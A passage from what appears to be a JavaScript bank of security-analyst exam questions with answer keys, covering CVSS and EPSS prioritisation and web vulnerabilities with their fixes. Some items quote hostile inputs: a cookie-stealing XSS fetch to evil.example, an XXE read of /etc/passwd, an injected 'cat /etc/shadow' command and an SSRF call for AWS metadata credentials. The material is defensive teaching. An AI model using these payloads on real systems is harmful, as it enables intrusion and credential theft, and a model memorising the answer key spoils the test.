      'The target application is written in Python instead of Java.',
      'The vendor published a security advisory on a Tuesday.',
    ],
    rationale: '`AC:H` signifies conditions beyond the attacker\'s direct control must hold for exploitation to succeed—such as winning a tight multi-threaded TOCTOU race window, non-default target configuration prerequisites, or active Man-in-the-Middle network positioning.',
    wrongReasons: [
      'deterministic single-request exploitation with no special preconditions is `AC:L` (Low complexity).',
      'programming language choice does not define CVSS Attack Complexity.',
      'advisory publication day has zero effect on technical exploit preconditions.',
    ],
    verify: () => computeCvss31Base({ AV: 'N', AC: 'H', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'N' }) === 7.4,
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A hospital prioritizes two identical `CVSS 8.1` (`EPSS 0.45`) Linux vulnerabilities: Server A hosts the public cafeteria lunch-menu PDF; Server B hosts real-time ICU bedside telemetry and HL7 ePHI routing. Which risk dimension differentiates Server B for immediate emergency patching?',
    answer: 'Asset criticality, patient-safety impact, and HIPAA ePHI data classification.',
    distractors: [
      'Alphabetical hostname sorting (`ICU-01` comes after `CAF-01`).',
      'Number of CPU cooling fans installed in Server A\'s rack.',
      'Replacing CVSS and EPSS with random lottery sampling.',
    ],
    rationale: 'When technical severity (`CVSS 8.1`) and threat probability (`EPSS 0.45`) are equal, **business/clinical asset criticality and data sensitivity** (`Risk = Threat * Vulnerability * Impact`) decisively elevate life-safety ICU + ePHI infrastructure (`CR:H/IR:H/AR:H`) to Tier-0 priority.',
    wrongReasons: [
      'alphabetical hostname order would patch the lunch menu (`CAF-01`) *before* `ICU-01`!',
      'rack fan counts have zero bearing on cybersecurity risk prioritization.',
      'random sampling ignores clinical safety and regulatory exposure.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Under U.S. CISA Binding Operational Directive **`BOD 22-01`**, why do private-sector enterprises—even though not federal civilian agencies—routinely ingest the **CISA KEV JSON feed** into their SIEM/VM platforms?',
    answer: 'CISA KEV provides a free, zero-noise list of CVEs actively weaponized by ransomware and APTs in the wild.',
    distractors: [
      'CISA KEV contains every theoretical `CVSS 0.1` typo ever assigned a CVE since 1999.',
      'Ingesting CISA KEV automatically installs Windows kernel patches without reboots.',
      'CISA KEV replaces firewall stateful packet inspection.',
    ],
    rationale: 'Out of `250,000+` published CVEs, fewer than `~1,500` appear in **CISA KEV**, yet those confirmed actively exploited flaws drive a disproportionate share of real-world ransomware and edge-appliance breaches—making KEV a universal Tier-0 remediation SLA trigger.',
    wrongReasons: [
      'KEV includes strictly CVEs with clear evidence of active exploitation + remediation guidance (~0.5% of NVD).',
      'threat feeds prioritize tickets and SLAs; patch deployment tools (WSUS/SCCM/Ansible) install patches.',
      'KEV is an intelligence/prioritization catalog rather than an inline firewall engine.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'An analystbuilds a composite vulnerability risk score `R = CVSS * (0.30 + 0.70 * EPSS) * AssetWeight` (`CrownJewel = 2.0`, `Standard = 1.0`, `Sandbox = 0.5`). Compute `R` for **Vuln X** (`CVSS 7.5`, `EPSS 0.90`, `CrownJewel`) vs **Vuln Y** (`CVSS 9.8`, `EPSS 0.02`, `Sandbox`).',
    answer: 'Vuln X = `13.95` vs Vuln Y = `1.54` (Vuln X scores ~9x higher priority).',
    distractors: [
      'Vuln X = `6.75` vs Vuln Y = `9.80` (Vuln Y outranks Vuln X).',
      'Vuln X = `15.00` vs Vuln Y = `4.90` (EPSS ignored).',
      'Vuln X = `4.50` vs Vuln Y = `0.20` (Base weights inverted).',
    ],
    rationale: 'For Vuln X: `7.5 * (0.30 + 0.70 * 0.90) * 2.0 = 7.5 * 0.93 * 2.0 = 13.95`; for Vuln Y: `9.8 * (0.30 + 0.70 * 0.02) * 0.5 = 9.8 * 0.314 * 0.5 = 1.5386 (~1.54)`, illustrating quantitatively how threat probability and asset criticality focus effort on true risk.',
    wrongReasons: [
      '`6.75` forgets the `0.30` baseline and `2.0` CrownJewel weight while leaving Vuln Y unweighted.',
      '`15.00` vs `4.90` multiplies `CVSS * AssetWeight` while ignoring EPSS completely.',
      'neither value matches the stated formula.',
    ],
    verify: () => {
      const rx = 7.5 * (0.30 + 0.70 * 0.90) * 2.0;
      const ry = 9.8 * (0.30 + 0.70 * 0.02) * 0.5;
      return Math.abs(rx - 13.95) < 1e-9 && Math.abs(ry - 1.5386) < 1e-9;
    },
  },
  {
    chapter: 2, topicId: 'CYSA2.3', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'What does `UI:R` (**User Interaction: Required**) in `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` (`7.8 High` on a malicious `.docx` / `.lnk` file flaw) tell the analyst about how exploitation occurs?',
    answer: 'A human user must take an action—such as opening a crafted attachment or clicking a lure—for the exploit to trigger.',
    distractors: [
      'The attacker must call the IT helpdesk and read a 12-digit voice passphrase.',
      'Zero user involvement is needed; unauthenticated network packets trigger RCE while idle.',
      'Only root users (`PR:H`) typing kernel debugger commands can trigger the flaw.',
    ],
    rationale: '`AV:L` + `PR:N` + `UI:R` is the standard CVSS v3.1 vector pattern for local file-format/macro/archive vulnerabilities (e.g., crafted PDF, Office document, or `.iso`/`.lnk` archive): the file lands via email/web, and a victim user must open it (`UI:R`) to execute code under their local user context.',
    wrongReasons: [
      '`UI:R` encompasses any routine victim click/file-open action rather than phone helpdesk social engineering.',
      'zero-click remote network exploitation is `AV:N / UI:N`, not `AV:L / UI:R`.',
      '`PR:N` specifies zero prior attacker privileges are needed before the victim opens the file.',
    ],
    verify: () => computeCvss31Base({ AV: 'L', AC: 'L', PR: 'N', UI: 'R', S: 'U', C: 'H', I: 'H', A: 'H' }) === 7.8,
  },

  // ================= CYSA2.4 (18 items) =================
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Code review reveals `String sql = "SELECT * FROM orders WHERE acct = \'" + req.getParameter("acct") + "\'";`. Which single coding change completely remediates this **SQL Injection (`CWE-89`)** flaw at the root cause?',
    answer: 'Refactor to a parameterized `PreparedStatement` with bound `?` placeholders.',
    distractors: [
      'Strip lowercase `select` strings using client-side React validation.',
      'Enforce TLS 1.3 and `HSTS` headers on the upstream load balancer.',
      'Base64-encode the `acct` query parameter in the HTML link.',
    ],
    rationale: '**Parameterized queries (`PreparedStatement` / bound ORM parameters)** compile the SQL execution AST structure *before* binding user input strictly as scalar literal data, making it mathematically impossible for input quotes or `UNION` keywords to alter SQL logic.',
    wrongReasons: [
      'attackers bypass client-side JavaScript directly with `curl`/Burp and bypass case-sensitive blocklists via `SeLeCt`.',
      'TLS encrypts the malicious SQLi payload safely in transit right into the vulnerable database parser!',
      'if the server Base64-decodes `acct` before string concatenation, SQL injection succeeds identically.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An AWS-hosted PDF generator accepts `/export?logoUrl=http://169.254.169.254/latest/meta-data/iam/security-credentials/web-prod-role` and renders the EC2 instance\'s temporary `AccessKeyId`, `SecretAccessKey`, and `Token` inside the downloaded PDF! Which flaw occurred, and which two defenses stop it?',
    answer: 'Server-Side Request Forgery (`SSRF`); enforce strict URL/IP allowlists and require EC2 **IMDSv2** (`HttpTokens=required`).',
    distractors: [
      'Cross-Site Scripting (`XSS`); add `HttpOnly` flags to session cookies.',
      'Cross-Site Request Forgery (`CSRF`); add `X-Frame-Options: SAMEORIGIN`.',
      'Insecure Deserialization; switch EC2 storage from `gp3` to `io2`.',
    ],
    rationale: 'Tricking a backend server into fetching link-local cloud metadata (`169.254.169.254`) is textbook **SSRF** (`OWASP A10:2021`); blocking private/link-local IP ranges via strict domain allowlists AND enforcing **AWS IMDSv2** (which requires a `PUT` request with `X-aws-ec2-metadata-token-ttl-seconds` that simple GET SSRF cannot forge) closes both layers.',
    wrongReasons: [
      '`HttpOnly` cookies protect browser `document.cookie` from client-side XSS, not server-side EC2 metadata fetches.',
      '`X-Frame-Options` prevents UI clickjacking iframes rather than server-side HTTP URL fetching.',
      'EBS disk volume types (`gp3`/`io2`) have zero effect on EC2 Instance Metadata Service HTTP requests.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Logged in as customer `user_id=5012`, a penetration tester calls `GET /api/v2/tax-returns/5013` with her own valid Bearer JWT and receives customer `5013`\'s full W-2 PDF! Which OWASP API Security Top 10 (#1) vulnerability is this, and how is it fixed?',
    answer: 'Broken Object Level Authorization (`BOLA` / `IDOR`); verify record ownership (`return.owner_id == jwt.sub`) server-side on every request.',
    distractors: [
      'Broken Authentication; require 20-character passwords at login.',
      'Reflected XSS; HTML-encode PDF binary byte streams.',
      'Missing CORS `*` wildcard; expose all headers to external origins.',
    ],
    rationale: '**BOLA / Insecure Direct Object Reference (`IDOR`)** occurs when an API checks *authentication* (valid JWT) without checking *object-level authorization* (whether `user 5012` is authorized to read resource `5013`); enforcing server-side ownership predicates (plus non-sequential UUIDs as defense in depth) fixes it.',
    wrongReasons: [
      'user `5012` authenticated legitimately with her own account—password length never stops horizontal object-ID tampering.',
      'returning another user\'s authorized PDF is an access-control failure rather than script injection.',
      'adding wildcard CORS (`*`) *weakens* cross-origin browser isolation rather than enforcing server authorization.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'A customer support dashboard renders ticket subjects directly into HTML via `innerHTML`, allowing an attacker to submit `<img src=x onerror="fetch(\'https://evil.example/\'+btoa(document.cookie))">` that fires whenever an admin opens the ticket queue. Classify this flaw and select the layered defense.',
    answer: 'Stored (Persistent) XSS; apply context-aware output encoding (`textContent`/escaped HTML) + `HttpOnly` cookies + strict `CSP`.',
    distractors: [
      'DOM-based SQL Injection; enable MySQL binary query logging.',
      'Reflected CSRF; disable HTTPS on the admin ticket dashboard.',
      'Buffer Overflow; enable stack canaries inside PostgreSQL.',
    ],
    rationale: 'Because the malicious `<img onerror=...>` payload is saved in the ticket database and executes later in every viewing admin\'s browser, it is **Stored XSS**; rendering untrusted text via safe DOM APIs/context-aware encoding fixes the bug, while `HttpOnly` blocks `document.cookie` reads and `Content-Security-Policy` blocks unauthorized script/connect origins.',
    wrongReasons: [
      'the payload executes JavaScript in the admin browser DOM rather than injecting SQL into MySQL.',
      'CSRF forges cross-site requests without running JavaScript, and disabling HTTPS exposes admin cookies in cleartext.',
      'HTML `innerHTML` script injection is a browser DOM flaw rather than a native C stack overflow.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A banking app relies solely on a session cookie (`SameSite=None; Secure`) with no anti-CSRF token. When a logged-in user visits a malicious blog containing an auto-submitting hidden `<form action="https://bank.example/transfer" method="POST">`, the browser attaches the cookie and transfers `$5,000`. What prevents this **CSRF (`CWE-352`)** attack?',
    answer: 'Require unpredictable per-session/request anti-CSRF tokens (plus `SameSite=Strict` or `Lax` cookies).',
    distractors: [
      'Add `HttpOnly` to the session cookie while keeping `SameSite=None` and no token.',
      'Parameterize the backend SQL `UPDATE accounts` statement.',
      'Upgrade the bank\'s TLS certificate from RSA-2048 to ECDSA P-384.',
    ],
    rationale: '`HttpOnly` stops JavaScript from *reading* `document.cookie`, but CSRF doesn\'t need to read the cookie—the browser *automatically attaches* it! Validating an unpredictable **Synchronizer Anti-CSRF Token** in a custom header/body field (paired with `SameSite=Lax/Strict`) stops cross-origin form forgery.',
    wrongReasons: [
      '`HttpOnly` cookies are still sent automatically by the browser on cross-site `POST` form submissions when `SameSite=None`!',
      'parameterized SQL prevents SQLi, whereas CSRF invokes legitimate application business logic as the authenticated victim.',
      'stronger TLS certificates encrypt the forged cross-origin `POST` cleanly without stopping CSRF.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'A promo-code API executes:\n1. `SELECT redeemed FROM coupons WHERE code = $1` (`returns false`)\n2. Calls an external loyalty microservice (`120 ms` latency)\n3. `UPDATE coupons SET redeemed = true` & credits `$50`\nAn attacker sends `20` parallel HTTP/2 single-packet requests simultaneously and receives **`$1,000`** (`20 * $50`) from one `$50` coupon! What vulnerability is this, and how is it remediated?',
    answer: 'Time-of-Check to Time-of-Use (`TOCTOU`) race condition; use atomic `UPDATE ... WHERE redeemed = false RETURNING *` or `SELECT FOR UPDATE` row locks.',
    distractors: [
      'Reflected XSS; add `X-Content-Type-Options: nosniff` headers.',
      'XML External Entity (`XXE`); disable external DTD resolution.',
      'Weak password hashing; migrate user passwords from MD5 to bcrypt.',
    ],
    rationale: 'Checking state (`redeemed == false`) in Step 1 and updating it `120 ms` later in Step 3 creates a `120 ms` **TOCTOU race window** (`CWE-367`) where 20 concurrent threads all read `false` before any writes `true`; performing an **atomic conditional database update** (`UPDATE coupons SET redeemed=true WHERE code=$1 AND redeemed=false`) guarantees exactly 1 thread wins (`1 row affected`).',
    wrongReasons: [
      '`nosniff` prevents MIME-type sniffing in browsers and has zero effect on backend database concurrency.',
      'no XML parsing occurs in this concurrent promo-code transaction flow.',
      'password hashing algorithms are unrelated to transactional coupon redemption atomicity.',
    ],
    verify: () => 20 * 50 === 1000,
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An API decodes JWT access tokens (`eyJhbGciOiJub25lIn0...`) using a misconfigured library that trusts whatever `alg` header the client supplies. An attacker sets `"alg": "none"`, edits `"role": "admin"`, strips the signature, and gains admin access! Which JWT validation rules prevent `alg:none` and HMAC/RSA confusion attacks?',
    answer: 'Hardcode an explicit server-side algorithm allowlist (e.g., `RS256` only), reject `alg: "none"`, and validate `iss`, `aud`, and `exp`.',
    distractors: [
      'Compress the JWT payload with `gzip` before Base64URL encoding.',
      'Store the JWT inside `localStorage` instead of an `HttpOnly` cookie.',
      'Shorten the `sub` username claim to fewer than eight characters.',
    ],
    rationale: 'Verifiers must **never** let an untrusted JWT header dictate verification mode (`"alg": "none"` bypasses signature checks completely; flipping `RS256 -> HS256` signs forged tokens using the *public* RSA key as an HMAC secret!); enforcing an explicit server-side `algorithms: ["RS256"]` allowlist plus `iss`/`aud`/`exp` checks closes both.',
    wrongReasons: [
      '`gzip` compression does nothing to provide cryptographic integrity on unsigned `alg:none` tokens.',
      '`localStorage` exposes JWTs to XSS theft and does not fix broken server-side signature verification.',
      'shortening `sub` claims leaves `"role": "admin"` signature bypass completely intact.',
    ],
    verify: () => JSON.parse(Buffer.from('eyJhbGciOiJub25lIn0', 'base64').toString('utf8')).alg === 'none',
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'A legacy Java invoice portal parses uploaded XML files and returns `/etc/passwd` contents when sent:\n`<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><invoice>&xxe;</invoice>`\nWhich vulnerability is this, and what single parser configuration disables it?',
    answer: 'XML External Entity (`XXE`) injection; disallow `DOCTYPE` declarations and disable external general/parameter entities in the XML parser.',
    distractors: [
      'Cross-Origin Resource Sharing (`CORS`) misconfiguration; set `Access-Control-Allow-Origin: *`.',
      'Clickjacking UI redress; set `Content-Security-Policy: frame-ancestors \'none\'`.',
      'HTTP Request Smuggling; enable `Transfer-Encoding: chunked` on backend Tomcat.',
    ],
    rationale: 'Processing untrusted `<!DOCTYPE ... <!ENTITY SYSTEM "file://...">>` declarations allows **XXE (`CWE-611`)** local file disclosure and internal SSRF; configuring `disallow-doctype-decl = true` and disabling `external-general-entities` / `external-parameter-entities` in the XML factory eliminates XXE completely.',
    wrongReasons: [
      'CORS headers govern browser cross-origin reads and never stop backend Java XML parsers from expanding `file://` entities.',
      '`frame-ancestors` stops iframe UI clickjacking rather than XML DTD expansion.',
      'chunked transfer-encoding settings are unrelated to XML DTD entity resolution.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'A Python microservice deserializes untrusted user session cookies via `pickle.loads(base64.b64decode(cookie))`, allowing an attacker\'s `__reduce__` payload to execute `os.system` on the server! What vulnerability occurred, and what replaces `pickle` safely?',
    answer: 'Insecure Deserialization (`CWE-502`); replace executable object serialization (`pickle`/Java `ObjectInputStream`) with schema-validated data-only `JSON` + HMAC/JWT.',
    distractors: [
      'Format-string bug; switch from `base64` to hexadecimal cookie encoding.',
      'Open Redirect; add `rel="noopener noreferrer"` to external anchor tags.',
      'Session Timeout; extend `pickle` cookie expiration from 1 hour to 7 days.',
    ],
    rationale: 'Native object serializers (`Python pickle`, `Java ObjectInputStream`, `PHP unserialize`, `.NET BinaryFormatter`) invoke arbitrary constructor/gadget chains (`__reduce__`) *during* deserialization before validation can run; using pure data formats (`JSON` validated against a strict schema and signed with HMAC) eliminates code-execution gadgets.',
    wrongReasons: [
      'hex-encoding the malicious `pickle` stream still triggers `__reduce__` RCE as soon as `pickle.loads()` runs.',
      '`rel="noopener"` hardens client-side browser tabs rather than server-side Python deserialization.',
      'longer cookie lifetimes keep the RCE vector exposed without fixing `pickle.loads()`.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'A profile-update endpoint runs `User.update(req.body)` directly on incoming JSON, allowing a normal user who sends `{"displayName": "Alex", "isAdmin": true, "accountBalance": 99999}` to overwrite internal privilege columns! What is this API flaw called, and how is it fixed?',
    answer: 'Mass Assignment / Broken Object Property Level Authorization; enforce explicit DTO field allowlists (`displayName` only).',
    distractors: [
      'Reflected XSS; URL-encode the `displayName` string on output.',
      'DNS Rebinding; lower TTLs on the API load balancer.',
      'Buffer Underflow; allocate 64 KB heap buffers per user.',
    ],
    rationale: 'Binding raw `req.body` JSON directly onto ORM database models allows **Mass Assignment (`OWASP API3:2023`)**; defining strict input DTO schemas/allowlists permitting only user-editable fields (`displayName`, `bio`) prevents privilege or balance tampering.',
    wrongReasons: [
      'output URL-encoding does not stop `User.update(req.body)` from writing `isAdmin: true` to the database.',
      'DNS rebinding targets local network services rather than ORM property binding.',
      'JSON ORM field binding is a business-logic authorization flaw rather than C heap memory management.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A network router diagnostic web page runs `system("ping -c 3 " + userIpInput)` as `root`. An authenticated operator submits `8.8.8.8; cat /etc/shadow` and receives password hashes! Which vulnerability is this, and how is it remediated safely?',
    answer: 'OS Command Injection (`CWE-78`); validate `userIpInput` strictly as an IPv4/IPv6 literal and invoke `execve`/`execFile` argument arrays without a shell.',
    distractors: [
      'LDAP Injection; escape parentheses inside Active Directory queries.',
      'Clickjacking; add `X-Frame-Options: DENY` to the router login page.',
      'Cross-Site Scripting; add `SameSite=Strict` to router cookies.',
    ],
    rationale: 'Passing concatenated user strings to `system()` / `/bin/sh -c` interprets shell metacharacters (`;`, `&&`, `|`, `` ` ``, `$()`); validating strict IP syntax AND calling shell-less APIs (`execFile("/bin/ping", ["-c", "3", ip])`) prevents shell command chaining completely.',
    wrongReasons: [
      'LDAP escaping does not sanitize `/bin/sh` `;` metacharacters.',
      '`X-Frame-Options` stops iframe overlays rather than authenticated backend command injection.',
      'cookie flags do not prevent an authenticated caller from passing `; cat /etc/shadow` to `system()`.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An API server sets HTTP response headers `Access-Control-Allow-Origin: <reflected Origin header>` AND `Access-Control-Allow-Credentials: true` dynamically for *every* incoming `Origin` without checking an allowlist! What does this CORS misconfiguration allow an attacker\'s website (`https://evil.example`) to do?',
    answer: 'Issue credentialed cross-origin `fetch()` calls from a victim\'s browser and **read** private API responses!',
    distractors: [
      'Execute arbitrary `root` shell commands directly on the API server kernel.',
      'Bypass parameterized SQL queries inside PostgreSQL.',
      'Intercept encrypted Wi-Fi WPA3 frames across nearby offices.',
    ],
    rationale: 'Browser Same-Origin Policy normally blocks `https://evil.example` from reading authenticated responses from `https://api.company.com`; reflecting arbitrary `Origin` headers alongside `Allow-Credentials: true` instructs the victim\'s browser to attach session cookies AND hand the confidential JSON response directly to `evil.example`\'s JavaScript!',
    wrongReasons: [
      'CORS relaxes browser Same-Origin Policy read isolation rather than executing OS shell commands on the server.',
      'CORS headers do not alter how backend SQL prepared statements execute.',
      'HTTP CORS headers operate at Layer 7 in browsers rather than Layer 2 WPA3 radio encryption.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'A reverse proxy parses `Content-Length` while the backend origin server prioritizes `Transfer-Encoding: chunked` on keep-alive TCP connections, letting an attacker\'s ambiguous payload poison the start of the *next* innocent user\'s HTTP request! What is this vulnerability, and what eliminates it?',
    answer: 'HTTP Request Smuggling (`CL.TE` desynchronization); normalize HTTP/2 end-to-end or reject ambiguous dual `CL + TE` headers at the proxy.',
    distractors: [
      'ARP Cache Poisoning; enable Dynamic ARP Inspection on access switches.',
      'DNS Zone Walking; switch from `NSEC` to `NSEC3` records.',
      'Integer Underflow in local desktop calculator utilities.',
    ],
    rationale: 'When a frontend proxy and backend server disagree on where one pipelined HTTP/1.1 request ends (`Content-Length` vs `Transfer-Encoding`), **HTTP Request Smuggling (`CWE-444`)** prepends attacker bytes onto the next user\'s request on the pooled connection—mitigated by strict RFC framing enforcement (rejecting dual `CL+TE`), disabling risky backend connection reuse, or speaking HTTP/2 end-to-end.',
    wrongReasons: [
      'DAI prevents Layer 2 Ethernet MAC-IP spoofing rather than Layer 7 proxy-to-origin HTTP framing desync.',
      'DNSSEC NSEC3 prevents zone enumeration rather than HTTP keep-alive smuggling.',
      'desktop calculators have nothing to do with reverse-proxy connection pooling.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'A file-upload portal checks only `req.file.mimetype == "image/png"` (from the client-supplied `Content-Type` header) and saves uploads directly into `/var/www/html/uploads/shell.php`, allowing an attacker to execute `GET /uploads/shell.php`. Which layered controls secure file uploads?',
    answer: 'Store uploads outside the webroot (e.g., private S3/object store) under random UUID filenames, verify magic bytes/re-encode images, and disable script execution.',
    distractors: [
      'Check `.png` in client-side JavaScript only while keeping `/var/www/html/uploads` executable.',
      'Increase PHP `upload_max_filesize` from 2 MB to 500 MB.',
      'Trust the HTTP `Referer` header to confirm uploads came from the profile page.',
    ],
    rationale: 'Attackers forge `Content-Type: image/png` and `Referer` headers trivially in Burp/curl; storing files outside executable webroots with server-generated UUID names (`no user filename/extension`), validating file magic headers/image re-encoding, and serving from a separate `nosniff` static domain prevents web-shell execution.',
    wrongReasons: [
      'client-side JS checks are bypassed in one `curl` request, leaving PHP execution wide open in `/uploads`.',
      'raising max upload size adds disk-exhaustion DoS risk without stopping `.php` web shells.',
      '`Referer` is an unauthenticated client-controlled HTTP header.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'In C/C++ heap management, a program calls `free(ptr)` on a `SessionUser` struct, fails to set `ptr = NULL`, and later invokes `ptr->authorize()` after an attacker allocates controlled data into that same heap chunk! Which memory-safety bug is this?',
    answer: 'Use-After-Free (`UAF` — `CWE-416`) dangling pointer dereference.',
    distractors: [
      'Null-pointer dereference (`CWE-476`) causing clean read-only crash only.',
      'SQL second-order stored procedure injection.',
      'Cleartext HTTP Basic authentication over port 80.',
    ],
    rationale: 'Dereferencing a **dangling pointer** after its heap allocation was freed (**Use-After-Free, `CWE-416`**) lets attackers groom the heap so controlled bytes occupy the freed slot—hijacking virtual function tables (`vtable`) for arbitrary code execution; modern smart pointers (`std::unique_ptr`), Rust ownership, and zeroing pointers (`ptr = nullptr`) prevent it.',
    wrongReasons: [
      'had `ptr` been set to `NULL`, dereferencing `0x0` would trigger an unexploitable user-space `SIGSEGV` rather than reading attacker-groomed heap vtables.',
      'C++ heap lifecycle bugs are unrelated to SQL stored procedures.',
      'HTTP transport headers do not cause C++ heap dangling-pointer dereferences.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'An OAuth login URL `https://sso.company.com/login?redirect_uri=https://evil-phish.example/capture` redirects users seamlessly to an external credential-harvesting clone right after they see the trusted `sso.company.com` URL! What flaw is this, and how is it fixed?',
    answer: 'Unvalidated Open Redirect (`CWE-601`) / OAuth `redirect_uri` flaw; enforce exact pre-registered URI allowlist matching.',
    distractors: [
      'Local File Inclusion (`LFI`); disable `/etc/hosts` read permissions.',
      'Buffer Over-read (`Heartbleed`); regenerate OpenSSH host keys.',
      'ARP Spoofing; enable Spanning Tree BPDU Guard.',
    ],
    rationale: '**Open Redirects** abuse user trust in the legitimate `sso.company.com` domain (and in OAuth 2.0 can leak authorization codes/tokens straight to `evil-phish.example`!); validating `redirect_uri` via **strict exact-match allowlists** (or relative internal paths only) closes the vector.',
    wrongReasons: [
      'LFI reads local server files rather than issuing HTTP `302` redirects to external domains.',
      'TLS heartbeat memory over-reads are unrelated to `redirect_uri` query validation.',
      'Layer 2 BPDU Guard protects switch topologies rather than SSO OAuth redirects.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A password-reset endpoint sends a **4-digit numeric PIN (`0000–9999`)** valid for 30 minutes with **zero rate limiting** on `/api/verify-pin`. At `200` requests/second, how many seconds at worst does an attacker need to exhaust all `10,000` PINs and take over any account?',
    answer: '50 seconds worst-case (`25` seconds average) — missing authentication rate-limiting + insufficient entropy.',
    distractors: [
      '86,400 seconds (`24 hours`) — brute-forcing 4 digits is computationally infeasible.',
      '5,000 seconds (`83 minutes`) — exceeds the 30-minute PIN expiration window.',
      '0.5 seconds — 4 decimal digits only yield 100 combinations.',
    ],
    rationale: '`10^4 = 10,000` possible 4-digit PINs divided by `200 req/s` takes **`50 seconds` maximum** (`25 seconds` expected average)—well inside the 30-minute window! Remediate with high-entropy `128-bit+` cryptographic reset tokens, strict per-account attempt caps (e.g., invalidate PIN after 5 failures), and IP/account rate limiting.',
    wrongReasons: [
      '`10,000 / 200` is `50 seconds`, not `86,400 seconds`.',
      '`5,000 seconds` corresponds to `2 req/s`, whereas unthrottled `200 req/s` finishes in `50 seconds`.',
      '`0000–9999` contains `10,000` values (`10^4`), not `100` (`10^2`).',
    ],
    verify: () => (10 ** 4) / 200 === 50,
  },
  {
    chapter: 2, topicId: 'CYSA2.4', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'During breach triage of a legacy database, an analyst finds user passwords stored as unsalted `MD5(password)`. Which modern memory-hard KDF should replace `MD5` so offline GPU cracking of leaked hashes becomes prohibitively expensive?',
    answer: '`Argon2id` (with unique per-user cryptographic salts; or `bcrypt` / `scrypt`).',
    distractors: [
      'Unsalted `SHA-256` single-round fast hashing.',
      '`Base64` reversible ASCII encoding with a fixed prefix.',
      '`CRC32` Ethernet frame checksums.',
    ],
    rationale: 'Fast cryptographic hashes (`MD5`, `SHA-1`, single-round `SHA-256`) compute at billions of hashes/second on consumer GPUs; OWASP recommends **`Argon2id`** (or tuned `bcrypt`/`PBKDF2-HMAC-SHA256`) with unique random per-user salts to defeat rainbow tables and impose steep memory + CPU cost per guess.',
    wrongReasons: [
      'unsalted single-round `SHA-256` is still an ultra-fast digest vulnerable to multi-billion-H/s GPU cracking and identical-password collisions.',
      '`Base64` is zero-key reversible encoding, not cryptographic password hashing.',
      '`CRC32` is a 32-bit non-cryptographic error-detection checksum.',
    ],
  },

  // ================= CYSA2.5 (18 items) =================
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'A zero-day RCE in a third-party Java web framework has **no vendor patch yet**, so the SOC deploys a custom CloudFront/ModSecurity WAF rule blocking the exploit header while restricting outbound egress from the app tier. How is this WAF + egress defense classified?',
    answer: 'Compensating control / virtual patching (mitigation reducing risk until full vendor remediation ships).',
    distractors: [
      'Permanent vulnerability remediation eliminating the Java bug from bytecode.',
      'Risk transfer shifting operational liability to the CDN vendor.',
      'Risk avoidance shutting down the entire company website.',
    ],
    rationale: 'Because the underlying vulnerable Java class still resides on the application server, a WAF **virtual patch** + egress restriction is a **compensating control (mitigation)** that lowers exploit likelihood and post-exploit C2 impact until the official vendor patch (**remediation**) is installed and verified.',
    wrongReasons: [
      'only patching/upgrading or removing the vulnerable code constitutes true vulnerability remediation.',
      'deploying technical WAF rules reduces risk technically rather than transferring financial loss via insurance.',
      'the application remains online serving customers rather than being decommissioned (risk avoidance).',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
